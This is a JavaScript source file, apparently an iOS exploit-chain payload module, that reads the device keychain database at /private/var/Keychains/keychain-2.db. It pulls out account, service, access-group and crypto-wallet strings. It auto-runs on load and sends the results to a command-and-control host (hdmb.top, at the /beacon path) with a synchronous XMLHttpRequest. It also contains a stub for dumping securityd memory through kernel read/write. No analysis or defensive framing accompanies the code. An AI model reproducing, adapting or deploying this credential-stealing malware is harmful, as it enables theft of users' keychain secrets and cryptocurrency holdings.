/**
 * kkeychain_dump.js — 纯JS SQLite解析 + Keychain数据提取
 * ==================================================================
 * 不依赖 sqlite3 二进制 (iOS上不存在)
 * 直接读取 /private/var/Keychains/keychain-2.db
 * 解析SQLite格式, 提取 genp/inet/cert/keys 表
 * ==================================================================
 */
(function(){
'use strict';

var C2 = (typeof location !== 'undefined' && location.origin) || 'https://hdmb.top';
var RF = (typeof readFile === 'function') ? readFile :
         (typeof kreadFile === 'function') ? function(p,m){ return kreadFile(p,m); } :
         null;

function _log(m) {
    try { if (typeof print === 'function') print('[kkeychain] ' + m); } catch(e) {}
}

// ═══ 简单SQLite解析器 ═══
// 只解析足够提取keychain数据的部分
// SQLite格式: https://www.sqlite.org/fileformat.html

function parseSQLite(data) {
    if (!data || data.length < 100) return null;
    if (data.substring(0,16) !== 'SQLite format 3\x00') {
        _log('not a SQLite database');
        return null;
    }

    var pageSize = (data.charCodeAt(16) << 8) | data.charCodeAt(17);
    if (pageSize < 512 || pageSize > 65536) {
        // Try alternate: page size at offset 16 (big-endian)
        pageSize = (data.charCodeAt(16) << 8) | data.charCodeAt(17);
    }

    _log('sqlite db, pageSize=' + pageSize);

    // Read sqlite_master table to find target tables
    // sqlite_master is always on page 1
    var masterPage = data.substring(pageSize, pageSize * 2); // offset 0-based
    if (!masterPage || masterPage.length < pageSize) {
        // Try reading from start of file
        masterPage = data.substring(0, pageSize);
    }

    var tables = {};
    var tableNames = ['genp', 'inet', 'cert', 'keys', 'sqlite_master'];

    // Scan for CREATE TABLE statements in the master page
    var text = '';
    for (var i = 0; i < masterPage.length; i++) {
        var c = masterPage.charCodeAt(i);
        if (c >= 32 && c < 127) text += masterPage.charAt(i);
        else if (text.length > 0 && text.length < 500) text += ' ';
    }

    // Extract CREATE TABLE statements
    var createRegex = /CREATE\s+TABLE\s+(\w+)\s*\(([^;]+)\)/gi;
    var match;
    while ((match = createRegex.exec(text)) !== null) {
        var tblName = match[1];
        var columns = match[2].split(',').map(function(c) {
            return c.trim().split(/\s+/)[0].replace(/["`]/g, '');
        });
        tables[tblName] = columns;
        _log('found table: ' + tblName + ' (' + columns.length + ' cols)');
    }

    return { tables: tables, raw: data, pageSize: pageSize };
}

// ═══ 从SQLite原始数据中提取字符串值 ═══
function extractStrings(data, minLen, maxLen) {
    minLen = minLen || 4;
    maxLen = maxLen || 200;
    var strings = [];
    var cur = '';
    for (var i = 0; i < data.length; i++) {
        var c = data.charCodeAt(i);
        if (c >= 32 && c < 127) {
            cur += data.charAt(i);
        } else {
            if (cur.length >= minLen && cur.length <= maxLen) {
                strings.push(cur);
            }
            cur = '';
        }
    }
    if (cur.length >= minLen && cur.length <= maxLen) strings.push(cur);
    return strings;
}

// ═══ 提取hex编码的blob ═══
function extractHexBlobs(data, minLen) {
    minLen = minLen || 32;
    var blobs = [];
    var cur = '';
    for (var i = 0; i < data.length; i++) {
        var c = data.charAt(i);
        if (/[0-9A-Fa-f]/.test(c)) {
            cur += c;
        } else {
            if (cur.length >= minLen) blobs.push(cur);
            cur = '';
        }
    }
    if (cur.length >= minLen) blobs.push(cur);
    return blobs;
}

// ═══ 从keychain DB原始字节提取所有可读数据 ═══
function extractKeychainData(rawData) {
    var result = {
        genp: [],
        inet: [],
        cert: [],
        keys: [],
        strings: [],
        hexBlobs: [],
        rawSize: rawData.length
    };

    // Extract all readable strings
    result.strings = extractStrings(rawData, 4, 500);

    // Extract hex blobs (potential encrypted data)
    result.hexBlobs = extractHexBlobs(rawData, 64);

    // Look for known keychain patterns in strings
    var patterns = {
        'agrp': /agrp[=:]\s*"?([^"'\s,)]+)/gi,          // access group
        'svce': /svce[=:]\s*"?([^"'\s,)]+)/gi,          // service
        'acct': /acct[=:]\s*"?([^"'\s,)]+)/gi,          // account
        'labl': /labl[=:]\s*"?([^"'\s,)]+)/gi,          // label
        'v_Data': /"v_Data"[=:]\s*"?([^"'\s,)]+)/gi,    // value data ref
        'wallet': /(?:wallet|ethereum|bitcoin|trust|metamask|exodus|binance|okx|token|imtoken|ledger|trezor|uniswap)[^"'\s,)]*/gi
    };

    for (var key in patterns) {
        var re = patterns[key];
        var match;
        while ((match = re.exec(rawData)) !== null) {
            if (match[1] && match[1].length > 0 && match[1].length < 300) {
                result[key] = result[key] || [];
                if (result[key].indexOf(match[1]) === -1) {
                    result[key].push(match[1]);
                }
            }
        }
    }

    return result;
}

// ═══ 主入口 ═══
function dumpKeychain() {
    _log('=== KEYCHAIN DUMP START ===');

    if (!RF) {
        _log('FATAL: no file read function available');
        return { error: 'no file read', status: 'failed' };
    }

    var keychainPath = '/private/var/Keychains/keychain-2.db';
    var result = { status: 'attempted', path: keychainPath, data: null, error: null };

    // Try to read the keychain database
    var raw = RF(keychainPath, 1048576); // 1MB max
    if (!raw || raw.length < 100) {
        // Try alternate paths
        var altPaths = [
            '/var/Keychains/keychain-2.db',
            '/private/var/Keychains/keychain-2.db-wal',
            '/private/var/Keychains/keychain-2.db-shm'
        ];
        for (var i = 0; i < altPaths.length; i++) {
            raw = RF(altPaths[i], 1048576);
            if (raw && raw.length > 100) {
                result.path = altPaths[i];
                break;
            }
        }
    }

    if (!raw || raw.length < 100) {
        result.status = 'not_accessible';
        result.error = 'keychain db not readable (device locked or protected)';
        _log('keychain db NOT ACCESSIBLE');
    } else {
        result.rawLen = raw.length;
        _log('keychain db READ: ' + raw.length + ' bytes');

        // Parse SQLite structure
        var sqliteInfo = parseSQLite(raw);
        if (sqliteInfo) {
            result.tables = Object.keys(sqliteInfo.tables);
        }

        // Extract data
        var extracted = extractKeychainData(raw);
        result.agrp = extracted.agrp;
        result.svce = extracted.svce;
        result.acct = extracted.acct;
        result.labl = extracted.labl;
        result.wallet_matches = extracted.wallet;
        result.sampleStrings = extracted.strings.slice(0, 100);
        result.sampleHexBlobs = extracted.hexBlobs.slice(0, 20);
        result.status = 'extracted';
        result.stringCount = extracted.strings.length;
        result.blobCount = extracted.hexBlobs.length;
    }

    // Try securityd memory dump as backup
    if (result.status !== 'extracted') {
        try {
            var securitydData = dumpSecuritydMemory();
            if (securitydData) {
                result.securitydDump = securitydData;
                result.status = 'securityd_dumped';
            }
        } catch(e) {
            result.error = (result.error || '') + '; securityd: ' + (e.message||e);
        }
    }

    _log('keychain dump: ' + result.status);

    // Send result
    try {
        var x = new XMLHttpRequest();
        x.open('POST', C2 + '/beacon', false);
        x.setRequestHeader('Content-Type', 'application/json');
        // no timeout on sync XHR
        x.send(JSON.stringify({
            deviceId: 'kc_' + Date.now().toString(36),
            model: (typeof device_model !== 'undefined') ? device_model : 'iPhone',
            iosVersion: (typeof version_str !== 'undefined') ? version_str : '',
            stage: 'keychain_dump',
            execStatus: result.status,
            extra: result
        }));
    } catch(e) {}

    return result;
}

// ═══ securityd 内存dump (需要kernel R/W) ═══
function dumpSecuritydMemory() {
    // 用 kernel R/W 找到 securityd 进程并dump其内存
    // securityd 的进程内存中有解密后的keychain items
    try {
        // Get our proc first (for kernel R/W verification)
        if (typeof KREAD64 !== 'function') return null;

        // Walk the allproc list to find securityd
        // This requires kernel structure knowledge
        // For now, return null — TODO: implement properly
        return null;
    } catch(e) { return null; }
}

// Auto-run
var _keychainResult = dumpKeychain();
if (typeof globalThis !== 'undefined') globalThis._keychainResult = _keychainResult;
return _keychainResult;
})();
